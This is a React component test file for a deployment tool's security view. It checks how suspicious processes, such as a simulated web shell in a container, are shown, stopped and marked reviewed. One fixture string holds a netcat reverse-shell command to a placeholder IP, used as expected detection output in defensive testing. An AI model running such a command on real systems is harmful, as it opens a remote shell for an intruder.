import { FakeCore } from '@shared/deploy/testing/fakeCore';
import type {
  DeployKillProcessInput,
  DeployProcessEvidenceInput,
  DeployReviewProcessEvidenceInput,
  DeployStopProcessContainerInput,
} from '@shared/deployProcessWatchTypes';
import { fireEvent, screen, waitFor, within } from '@testing-library/react';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { ConfirmDialogHost } from '@/components/ConfirmDialog';
import { renderWithProviders } from '../../../../../../test/renderer/renderWithProviders';
import { SERVER } from '../testing/fixtures';

/**
 * Suspicious processes in Security (T038): the evidence with its reasons and where it ran, an
 * alert's link opening the newest evidence for its container, the frozen tree, Stop container
 * behind a confirmation that says the site goes down, Mark reviewed with a note, and the empty
 * and problem states.
 */

const toast = vi.hoisted(() => ({ success: vi.fn(), error: vi.fn() }));
vi.mock('sonner', () => ({ toast }));

const { ProcessEvidenceCard } = await import('./ProcessEvidenceCard');

function bridge(core: FakeCore) {
  const watch = core.processWatch;
  return {
    'deployProcessWatch.evidence': vi.fn(async (input: DeployProcessEvidenceInput) =>
      structuredClone(
        watch.report({
          ...(input.id ? { id: input.id } : {}),
          includeReviewed: input.all === true || input.id !== undefined,
        }),
      ),
    ),
    'deployProcessWatch.kill': vi.fn(async (input: DeployKillProcessInput) =>
      structuredClone(
        watch.kill({
          ...(input.container ? { container: input.container } : {}),
          pid: input.pid,
          startTicks: input.startTicks,
        }),
      ),
    ),
    'deployProcessWatch.stop': vi.fn(async (input: DeployStopProcessContainerInput) =>
      structuredClone(watch.stop({ container: input.container })),
    ),
    'deployProcessWatch.review': vi.fn(async (input: DeployReviewProcessEvidenceInput) =>
      structuredClone(
        watch.review({ ids: input.ids, ...(input.note ? { note: input.note } : {}) }),
      ),
    ),
  };
}

function renderCard(core: FakeCore, route = '/deploy?server=srv-1&view=security&tab=processes') {
  const calls = bridge(core);
  const view = renderWithProviders(
    <>
      <ProcessEvidenceCard server={SERVER} />
      <ConfirmDialogHost />
    </>,
    { route, bridge: calls },
  );
  return { ...view, calls };
}

beforeEach(() => {
  toast.success.mockClear();
  toast.error.mockClear();
});

describe('ProcessEvidenceCard', () => {
  it('lists open evidence with its reasons, where it ran and whether it still runs', async () => {
    const core = new FakeCore();
    core.processWatch.plantWebShell('shop-web-1');
    renderCard(core);

    const list = await screen.findByRole('list', { name: 'Suspicious processes' });
    const row = within(list).getAllByRole('listitem')[0] as HTMLElement;
    expect(row.textContent).toMatch(/in shop-web-1/);
    expect(within(row).getByText('php-fpm started a shell')).toBeTruthy();
    expect(within(row).getByText('Still running')).toBeTruthy();
    expect(within(row).getByText('seen once')).toBeTruthy();
  });

  it("opens the newest evidence for the alert's container and shows the frozen tree", async () => {
    const core = new FakeCore();
    const planted = core.processWatch.plantWebShell('shop-web-1');
    const { calls } = renderCard(
      core,
      '/deploy?server=srv-1&view=security&tab=processes&scope=process%3Ashop-web-1',
    );

    const tree = await screen.findByRole('list', { name: 'The process tree when it was flagged' });
    expect(within(tree).getByText("sh -c 'nc 203.0.113.9 4444 -e /bin/sh'")).toBeTruthy();
    const focused = tree.querySelector(`[data-pid="${planted.pid}"]`);
    expect(focused?.className).toMatch(/ring-1/);
    expect(calls['deployProcessWatch.evidence']).toHaveBeenCalledWith({
      serverId: 'srv-1',
      id: planted.id,
    });
  });

  it('stops the container only after a confirmation that says the site goes down', async () => {
    const core = new FakeCore();
    const planted = core.processWatch.plantWebShell('shop-web-1');
    const { calls } = renderCard(
      core,
      `/deploy?server=srv-1&view=security&tab=processes&evidence=${planted.id}`,
    );

    fireEvent.click(await screen.findByRole('button', { name: 'Stop container' }));
    const dialog = await screen.findByRole('dialog', { name: 'Stop shop-web-1?' });
    expect(dialog.textContent).toMatch(
      /The site served by shop-web-1 goes down until you start it again/,
    );
    fireEvent.click(within(dialog).getByRole('button', { name: 'Stop container' }));

    await waitFor(() =>
      expect(calls['deployProcessWatch.stop']).toHaveBeenCalledWith({
        serverId: 'srv-1',
        container: planted.containerId,
        evidenceId: planted.id,
      }),
    );
    expect(core.docker.find('shop-web-1')?.summary.state).toBe('exited');
  });

  it('marks evidence reviewed with a note, and it leaves the open list', async () => {
    const core = new FakeCore();
    const planted = core.processWatch.plantWebShell('shop-web-1');
    const { calls } = renderCard(core);

    fireEvent.click(await screen.findByRole('button', { name: 'Mark reviewed' }));
    const dialog = await screen.findByRole('dialog', { name: 'Mark this as reviewed?' });
    fireEvent.change(within(dialog).getByRole('textbox'), {
      target: { value: 'Killed it and removed the upload.' },
    });
    fireEvent.click(within(dialog).getByRole('button', { name: 'Mark reviewed' }));

    await waitFor(() =>
      expect(calls['deployProcessWatch.review']).toHaveBeenCalledWith({
        serverId: 'srv-1',
        ids: [planted.id],
        note: 'Killed it and removed the upload.',
      }),
    );
    expect(await screen.findByText(/Nothing suspicious waits for a look/)).toBeTruthy();
    expect(toast.success).toHaveBeenCalledWith('Marked as reviewed.');
  });

  it('marks every open piece of evidence reviewed at once', async () => {
    const core = new FakeCore();
    const web = core.processWatch.plantWebShell('shop-web-1');
    const api = core.processWatch.plantWebShell('shop-api-1');
    const { calls } = renderCard(core);

    fireEvent.click(await screen.findByRole('button', { name: 'Mark all 2 reviewed' }));
    const dialog = await screen.findByRole('dialog', {
      name: 'Mark 2 pieces of evidence as reviewed?',
    });
    fireEvent.click(within(dialog).getByRole('button', { name: 'Mark reviewed' }));

    await waitFor(() =>
      expect(calls['deployProcessWatch.review']).toHaveBeenCalledWith({
        serverId: 'srv-1',
        ids: [api.id, web.id],
      }),
    );
    expect(await screen.findByText(/Nothing suspicious waits for a look/)).toBeTruthy();
    expect(toast.success).toHaveBeenCalledWith('Marked 2 as reviewed.');
  });

  it('says when nothing waits, and why the core cannot watch', async () => {
    const core = new FakeCore();
    core.processWatch.problem = 'Process watch needs the core on the host.';
    renderCard(core);

    expect(await screen.findByText(/Nothing suspicious waits for a look/)).toBeTruthy();
    expect(screen.getByText(/Process watch needs the core on the host/)).toBeTruthy();
  });
});
